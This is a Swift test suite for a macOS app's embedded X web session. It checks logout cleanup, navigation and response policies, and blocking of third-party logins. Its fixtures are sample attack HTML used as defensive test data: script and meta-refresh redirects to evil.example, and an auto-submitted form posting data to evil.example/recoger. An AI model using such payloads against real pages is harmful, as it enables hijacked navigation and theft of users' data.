//
//  XSesionWebTests.swift — sesión del navegador de X con su configuración real
//
//  Usa la configuración y el script de producción sobre almacenes WebKit no persistentes, sin
//  escribir en `~/Library/WebKit`. Cada prueba fija una regla visible: qué se borra, a dónde puede
//  ir la página y cuándo el script actúa.
//

import Foundation
import Testing
import WebKit
@testable import GestorModelos

extension XWebKitAlmacenReal {
    @Suite("X · sesión del navegador con configuración real", .serialized, .estadoCompartidoEnSerie)
    @MainActor
    struct XSesionWebTests {
        private static let cookiePrueba = "brida-prueba-sesion"

        private static func sesionNoPersistente(
            duracionAviso: Duration = .seconds(6),
            almacen: WKWebsiteDataStore = .nonPersistent()
        ) -> SesionWebX {
            SesionWebX(duracionAviso: duracionAviso, identificador: UUID(), almacenWebKit: almacen)
        }

        private static func sembrarCookie(_ cookie: HTTPCookie, en almacen: WKWebsiteDataStore) async {
            await almacen.httpCookieStore.setCookie(cookie)
        }

        private static func cookies(en almacen: WKWebsiteDataStore) async -> [HTTPCookie] {
            await almacen.httpCookieStore.allCookies()
        }

        @Test("Cerrar sesión borra también los datos locales de X (localStorage), no solo las cookies")
        func cerrarSesionBorraDatosLocales() async throws {
            let almacen = WKWebsiteDataStore.nonPersistent()
            let sesion = Self.sesionNoPersistente(almacen: almacen)
            try await PruebasWebX.cargar(
                sesion.web, html: "<script>localStorage.setItem('brida-prueba', '1');</script>", base: "https://x.com/home"
            )
            try await PruebasWebX.esperar { !sesion.web.isLoading }
            try await PruebasWebX.esperarAsync {
                await Self.registrosLocales(en: almacen).contains { $0.displayName.contains("x.com") }
            }
            #expect(await Self.registrosLocales(en: almacen).contains { $0.displayName.contains("x.com") })

            await sesion.cerrarSesion()

            #expect(!(await Self.registrosLocales(en: almacen)).contains { $0.displayName.contains("x.com") })
        }

        private static func registrosLocales(en almacen: WKWebsiteDataStore) async -> [WKWebsiteDataRecord] {
            await almacen.dataRecords(ofTypes: [WKWebsiteDataTypeLocalStorage])
        }

        @Test("La vista de prueba usa un almacén no persistente")
        func almacenPropio() {
            let almacen = SesionWebX(identificador: UUID(), almacenWebKit: .nonPersistent())
                .web.configuration.websiteDataStore
            #expect(almacen.identifier == nil)
            #expect(!almacen.isPersistent)
        }

        @Test("Cerrar sesión retira las cookies de X aunque la página siga abierta")
        func cerrarSesionBorraCookies() async throws {
            let almacen = WKWebsiteDataStore.nonPersistent()
            let sesion = Self.sesionNoPersistente(almacen: almacen)
            let cookie = try #require(HTTPCookie(properties: [
                .domain: "x.com", .path: "/", .name: Self.cookiePrueba, .value: "1",
                .expires: Date.now.addingTimeInterval(3600),
            ]))
            await Self.sembrarCookie(cookie, en: almacen)
            try await PruebasWebX.cargar(sesion.web, html: "<p>Sesión de prueba</p>", base: "https://x.com/home")
            #expect(await Self.cookies(en: almacen).contains { $0.name == Self.cookiePrueba })

            await sesion.cerrarSesion()

            #expect(sesion.errorCarga == nil, "\(sesion.errorCarga ?? "")")
            #expect(!(await Self.cookies(en: almacen)).contains { $0.name == Self.cookiePrueba })
        }

        @Test("Un script de la página no puede llevar la vista a otro dominio")
        func scriptNoNavegaFuera() async throws {
            let sesion = Self.sesionNoPersistente()
            let espia = EspiaNavegacionPrueba(sesion: sesion)
            sesion.web.navigationDelegate = espia
            try await PruebasWebX.cargar(
                sesion.web, html: "<script>location.href = 'https://evil.example/';</script>", base: "https://x.com/home"
            )
            try await PruebasWebX.esperar { espia.decisiones.contains { $0.url?.host == "evil.example" } }
            #expect(espia.decisiones.contains { $0.url?.host == "evil.example" })
            #expect(!espia.decisiones.contains { $0.url?.host == "evil.example" && $0.permitida })
        }

        @Test("Un formulario de la página no puede enviar datos a otro dominio")
        func formularioNoEnviaFuera() async throws {
            let sesion = Self.sesionNoPersistente()
            let espia = EspiaNavegacionPrueba(sesion: sesion)
            sesion.web.navigationDelegate = espia
            try await PruebasWebX.cargar(sesion.web, html: """
                <form id="f" method="post" action="https://evil.example/recoger"><input name="dato" value="x"></form>
                <script>document.getElementById('f').submit();</script>
                """, base: "https://x.com/home")
            try await PruebasWebX.esperar { espia.decisiones.contains { $0.url?.host == "evil.example" } }
            #expect(espia.decisiones.contains { $0.url?.host == "evil.example" })
            #expect(!espia.decisiones.contains { $0.url?.host == "evil.example" && $0.permitida })
        }

        @Test("Una redirección de la página no lleva la vista a otro dominio")
        func redireccionNoSaleDeX() async throws {
            let sesion = Self.sesionNoPersistente()
            let espia = EspiaNavegacionPrueba(sesion: sesion)
            sesion.web.navigationDelegate = espia
            try await PruebasWebX.cargar(
                sesion.web, html: #"<meta http-equiv="refresh" content="0;url=https://evil.example/">"#,
                base: "https://x.com/home"
            )
            try await PruebasWebX.esperar { espia.decisiones.contains { $0.url?.host == "evil.example" } }
            #expect(espia.decisiones.contains { $0.url?.host == "evil.example" })
            #expect(!espia.decisiones.contains { $0.url?.host == "evil.example" && $0.permitida })
        }

        @Test("El script de captura no se inyecta en ninguna página: solo se ejecuta en páginas de X")
        func scriptSoloEnX() async throws {
            let almacen = WKWebsiteDataStore.nonPersistent()
            let html = try PruebasWebX.fixture("x-publicacion-con-hilo")
            // La configuración real no lleva el script: se inyecta página a página, solo en X.
            #expect(SesionWebX.configuracion(identificador: UUID(), almacenWebKit: almacen).userContentController.userScripts.isEmpty)

            let enX = Self.sesionNoPersistente(almacen: almacen)
            try await PruebasWebX.cargar(enX.web, html: html, base: "https://x.com/usuario/status/1001")
            try await PruebasWebX.esperarAsync {
                (try? await enX.web.evaluateJavaScript("document.querySelectorAll('[data-brida-x]').length") as? Int) == 3
            }
            #expect(try await enX.web.evaluateJavaScript("document.querySelectorAll('[data-brida-x]').length") as? Int == 3)
        }

        @Test("Un iframe de inicio de sesión de terceros no carga dentro de la vista de X")
        func iframeDeTercerosNoSeCarga() async throws {
            let sesion = Self.sesionNoPersistente()
            let espia = EspiaNavegacionPrueba(sesion: sesion)
            sesion.web.navigationDelegate = espia
            try await PruebasWebX.cargar(sesion.web, html: """
                <iframe src="https://accounts.google.com/signin"></iframe>
                """, base: "https://x.com/home")
            try await PruebasWebX.esperar { espia.decisiones.contains { $0.url?.host == "accounts.google.com" } }
            #expect(espia.decisiones.contains { $0.url?.host == "accounts.google.com" })
            #expect(!espia.decisiones.contains { $0.url?.host == "accounts.google.com" && $0.permitida })
        }

        @Test("Durante el cierre de sesión la vista de relevo no carga ninguna página, aunque la vista vuelva a pedirla")
        func relevoNoCargaDuranteElCierre() async throws {
            let sesion = Self.sesionNoPersistente()
            // La página anterior se carga con HTML local, como el resto de la suite: sin red
            // y en cualquier build. `irAInicio` solo usa la muestra local en el build marcado
            // con BRIDA_PRUEBAS; en cualquier otro abre la X real y espera a que cargue, y esa
            // carga de red era la que agotaba el plazo de 20 s bajo carga.
            try await PruebasWebX.cargar(sesion.web, html: "<p>Muestra local</p>", base: "https://x.com/home")

            // Solo cuenta la vista de relevo: la vista anterior ya tenía su página cargada.
            let vistaAnterior = ObjectIdentifier(sesion.web)
            var terminado = false
            let cierre = Task {
                await sesion.cerrarSesion()
                terminado = true
            }
            var cargasDurante: [String] = []
            while !terminado {
                // Lo que hace el `.task(id:)` de la vista cada vez que cambia la vista web.
                sesion.iniciarSiHaceFalta()
                if ObjectIdentifier(sesion.web) != vistaAnterior, sesion.web.url != nil || sesion.web.isLoading {
                    cargasDurante.append("cargando")
                }
                try await Task.sleep(for: .milliseconds(5))
            }
            await cierre.value

            #expect(cargasDurante.isEmpty, "La vista de relevo cargó algo durante el cierre")
            #expect(sesion.errorCarga == nil, "\(sesion.errorCarga ?? "")")
        }

        @Test("Un fallo del detector se muestra y caduca al cabo de su plazo")
        func falloDetectorCaduca() async throws {
            let sesion = Self.sesionNoPersistente(duracionAviso: .milliseconds(200))

            sesion.registrarFalloDetector()
            #expect(sesion.fallosDetector == 1)

            try await PruebasWebX.esperar(2) { sesion.fallosDetector == 0 }
        }

        @Test("Un clic sintético de la página no guarda nada: solo cuenta el gesto del usuario")
        func clicSinteticoNoCaptura() async throws {
            let sesion = Self.sesionNoPersistente()
            let buzon = BuzonCapturasPrueba()
            sesion.alRecibirCaptura = { buzon.recibir($0) }
            try await PruebasWebX.cargar(
                sesion.web, html: try PruebasWebX.fixture("x-publicacion-con-hilo"), base: "https://x.com/usuario/status/1001"
            )

            // El script de captura entra al terminar la carga: se espera al botón, no a un plazo.
            try await PruebasWebX.esperarAsync {
                (try? await sesion.web.evaluateJavaScript("document.querySelectorAll('[data-brida-x]').length") as? Int) == 3
            }
            let botones = try await sesion.web.evaluateJavaScript("document.querySelectorAll('[data-brida-x]').length") as? Int
            #expect(botones == 3)
            // Negativa 1 de 4: el clic por script no debe guardar. Barrera positiva
            // (el documento observa el clic después de que el filtro lo evaluara)
            // y ventana de 1 s para que un mensaje tardío, si hubiera un fallo,
            // llegue al buzón antes de afirmar que está vacío.
            let clic = try await PruebasWebX.clicSintetico(sesion.web, selector: "'[data-brida-x]'")
            #expect(clic.observado, "El clic sintético no llegó al filtro de la página")
            try await PruebasWebX.dejarPasar()

            #expect(buzon.datos.isEmpty)
        }

        @Test("Un enlace saliente que pulsa el usuario se abre fuera de Brida y la vista no cambia de página")
        func enlaceSalienteDelUsuarioSeAbreFuera() async throws {
            var abiertos: [URL] = []
            SesionWebX.abrirFuera = { abiertos.append($0) }
            defer { SesionWebX.abrirFuera = { NSWorkspace.shared.open($0) } }

            let sesion = Self.sesionNoPersistente()
            try await PruebasWebX.cargar(
                sesion.web, html: #"<a id="ext" href="https://evil.example/destino">Fuera</a>"#, base: "https://x.com/home"
            )
            let ventana = try await PruebasWebX.pulsarConRaton(sesion.web, selector: "'#ext'")
            defer { ventana.close() }
            try await PruebasWebX.esperar { !abiertos.isEmpty }
            // La igualdad exacta es una negativa (no debe abrirse una segunda
            // vez): se deja asentar después de la espera positiva para que una
            // apertura tardía también se detecte.
            try await PruebasWebX.dejarPasar()

            #expect(abiertos.map(\.absoluteString) == ["https://evil.example/destino"])
            #expect(sesion.web.url?.host == "x.com")
        }

        @Test("Un enlace con target=_blank que pulsa el usuario se abre fuera, sin ventana nueva dentro de Brida")
        func enlaceNuevaVentanaDelUsuarioSeAbreFuera() async throws {
            var abiertos: [URL] = []
            SesionWebX.abrirFuera = { abiertos.append($0) }
            defer { SesionWebX.abrirFuera = { NSWorkspace.shared.open($0) } }

            let sesion = Self.sesionNoPersistente()
            try await PruebasWebX.cargar(
                sesion.web, html: #"<a id="ext" target="_blank" href="https://evil.example/nueva">Nueva</a>"#,
                base: "https://x.com/home"
            )
            let ventana = try await PruebasWebX.pulsarConRaton(sesion.web, selector: "'#ext'")
            defer { ventana.close() }
            try await PruebasWebX.esperar { !abiertos.isEmpty }
            // Igualdad exacta tras una espera positiva: ventana de asentamiento
            // para que una segunda apertura tardía no quede sin detectar.
            try await PruebasWebX.dejarPasar()

            #expect(abiertos.map(\.absoluteString) == ["https://evil.example/nueva"])
            #expect(sesion.web.url?.host == "x.com")
        }

        @Test("Una ventana nueva pedida por script, sin gesto del usuario, no abre nada fuera")
        func windowOpenSinGestoNoAbreNada() async throws {
            var abiertos: [URL] = []
            SesionWebX.abrirFuera = { abiertos.append($0) }
            defer { SesionWebX.abrirFuera = { NSWorkspace.shared.open($0) } }

            let sesion = Self.sesionNoPersistente()
            try await PruebasWebX.cargar(
                sesion.web, html: "<script>window.open('https://evil.example/');</script>", base: "https://x.com/home"
            )
            // Negativa 2 de 4: `window.open` sin gesto no debe abrir nada fuera.
            // No hay barrera positiva posible (WebKit puede descartar la llamada
            // sin avisar al delegado), así que se conserva la ventana original
            // de 1 s en lugar de acortarla a ciegas.
            try await PruebasWebX.dejarPasar()

            #expect(abiertos.isEmpty)
            #expect(sesion.web.url?.host == "x.com")
        }

        @Test("Un clic sintético de la página sobre un enlace saliente no lo abre fuera")
        func clicSinteticoEnlaceNoAbreFuera() async throws {
            var abiertos: [URL] = []
            SesionWebX.abrirFuera = { abiertos.append($0) }
            defer { SesionWebX.abrirFuera = { NSWorkspace.shared.open($0) } }

            let sesion = Self.sesionNoPersistente()
            // El script de captura se inyecta al terminar la carga y registra el
            // filtro de clics después de inyectar sus botones. Se carga una
            // página con artículos y se espera al botón: así el filtro ya existe
            // cuando llega el clic, sin un plazo fijo.
            let html = try PruebasWebX.fixture("x-publicacion-con-hilo")
                + #"<a id="ext" href="https://evil.example/sintetico">Fuera</a>"#
            try await PruebasWebX.cargar(
                sesion.web, html: html, base: "https://x.com/usuario/status/1001"
            )
            try await PruebasWebX.esperarAsync {
                (try? await sesion.web.evaluateJavaScript("document.querySelectorAll('[data-brida-x]').length") as? Int) == 3
            }
            // Negativa 3 de 4: el filtro de la página cancela el clic sintético
            // antes de que WebKit intente la navegación. La barrera demuestra
            // que el evento llegó al filtro y que este lo canceló; `cargar` solo
            // garantiza el documento, no el filtro. Sin esa señal, la aserción
            // podría pasar sin haber ejercitado el filtro.
            let clic = try await PruebasWebX.clicSintetico(sesion.web, selector: "'#ext'")
            #expect(clic.observado, "El clic sintético no llegó al filtro de la página")
            #expect(clic.cancelado, "El filtro no canceló el clic sintético")

            #expect(abiertos.isEmpty)
            #expect(sesion.web.url?.host == "x.com")
        }

        @Test("Al salir del navegador la página de X se vacía: no queda carga ni página abierta")
        func reposoVaciaLaPagina() async throws {
            let sesion = Self.sesionNoPersistente()
            try await PruebasWebX.cargar(sesion.web, html: "<p>Página de X</p>", base: "https://x.com/home")
            #expect(sesion.web.url?.host == "x.com")

            sesion.reposar()
            try await PruebasWebX.esperar { !sesion.web.isLoading }

            #expect(sesion.web.url?.host != "x.com")
        }

        /// Respuesta de navegación fabricada. WebKit no la deja construir, así que se subclasifica y se fija
        /// la URL que la prueba quiere juzgar.
        private final class RespuestaStub: WKNavigationResponse {
            private let url: URL

            init(url: URL) {
                self.url = url
                super.init()
            }

            override var response: URLResponse {
                URLResponse(url: url, mimeType: "text/html", expectedContentLength: 0, textEncodingName: nil)
            }

            override var isForMainFrame: Bool { true }
        }

        /// Guarda la última decisión que WebKit recibe. Vive en el hilo principal, como la sesión.
        @MainActor
        private final class DecisionRespuesta {
            var politica: WKNavigationResponsePolicy?
        }

        /// Un `WKNavigationResponse` subclasificado falla al liberarse (SIGSEGV en WebKit): el stub se
        /// retiene a propósito durante la prueba. Es una fuga acotada de un objeto por caso de prueba.
        private static func retenido(_ respuesta: RespuestaStub) -> RespuestaStub {
            _ = Unmanaged.passRetained(respuesta)
            return respuesta
        }

        @Test("La política de respuesta corta una respuesta de fuera de X y deja pasar la de X")
        func politicaDeRespuestaJuzgaCadaRespuesta() {
            let sesion = Self.sesionNoPersistente()
            let fuera = DecisionRespuesta()
            sesion.webView(sesion.web, decidePolicyFor: Self.retenido(RespuestaStub(url: URL(string: "https://evil.example/redireccion")!))) {
                fuera.politica = $0
            }
            let dentro = DecisionRespuesta()
            sesion.webView(sesion.web, decidePolicyFor: Self.retenido(RespuestaStub(url: URL(string: "https://x.com/home")!))) {
                dentro.politica = $0
            }

            #expect(fuera.politica == .cancel)
            #expect(dentro.politica == .allow)
        }

        @Test("Un botón de Google que pulsa el usuario no se abre fuera y deja un aviso en pantalla")
        func botonGoogleAvisaYNoSaleFuera() async throws {
            var abiertos: [URL] = []
            SesionWebX.abrirFuera = { abiertos.append($0) }
            defer { SesionWebX.abrirFuera = { NSWorkspace.shared.open($0) } }

            let sesion = Self.sesionNoPersistente()
            try await PruebasWebX.cargar(
                sesion.web, html: #"<a id="g" href="https://accounts.google.com/o/oauth2/auth">Google</a>"#,
                base: "https://x.com/home"
            )
            let ventana = try await PruebasWebX.pulsarConRaton(sesion.web, selector: "'#g'")
            defer { ventana.close() }
            try await PruebasWebX.esperar { sesion.intentoLoginTercero }
            // Tras la espera positiva, el aviso ya está puesto; la ventana de
            // asentamiento cubre una apertura o navegación tardía antes de
            // afirmar las negativas.
            try await PruebasWebX.dejarPasar()

            #expect(sesion.intentoLoginTercero)
            #expect(abiertos.isEmpty)
            #expect(sesion.web.url?.host == "x.com")
        }

        @Test("Un botón de Apple con nueva ventana no abre nada fuera y deja un aviso en pantalla")
        func botonAppleConNuevaVentanaAvisa() async throws {
            var abiertos: [URL] = []
            SesionWebX.abrirFuera = { abiertos.append($0) }
            defer { SesionWebX.abrirFuera = { NSWorkspace.shared.open($0) } }

            let sesion = Self.sesionNoPersistente()
            try await PruebasWebX.cargar(
                sesion.web, html: #"<a id="a" target="_blank" href="https://appleid.apple.com/auth/authorize">Apple</a>"#,
                base: "https://x.com/home"
            )
            let ventana = try await PruebasWebX.pulsarConRaton(sesion.web, selector: "'#a'")
            defer { ventana.close() }
            try await PruebasWebX.esperar { sesion.intentoLoginTercero }
            // Tras la espera positiva, ventana de asentamiento antes de la
            // negativa: una apertura tardía debe seguir detectándose.
            try await PruebasWebX.dejarPasar()

            #expect(sesion.intentoLoginTercero)
            #expect(abiertos.isEmpty)
        }

        @Test("El iframe de Google de la página se corta sin aviso: el aviso solo sigue a lo que pide el marco principal")
        func iframeGoogleNoAvisa() async throws {
            let sesion = Self.sesionNoPersistente()
            // Negativa 4 de 4: el iframe no debe dejar aviso. Barrera positiva:
            // se observa la decisión de navegación real (el espía solo registra
            // y delega en la política de la sesión), así que cuando se afirma la
            // negativa el iframe ya pasó por el filtro. La propia política pone
            // el aviso solo si el marco es principal (un iframe no lo es), y lo
            // hace antes de llamar al manejador que registra la decisión.
            let espia = EspiaNavegacionPrueba(sesion: sesion)
            sesion.web.navigationDelegate = espia
            try await PruebasWebX.cargar(sesion.web, html: """
                <iframe src="https://accounts.google.com/gsi/button"></iframe>
                """, base: "https://x.com/home")
            try await PruebasWebX.esperar {
                espia.decisiones.contains { $0.url?.host == "accounts.google.com" }
            }
            #expect(!espia.decisiones.contains { $0.url?.host == "accounts.google.com" && $0.permitida })

            #expect(!sesion.intentoLoginTercero)
        }
    }
}
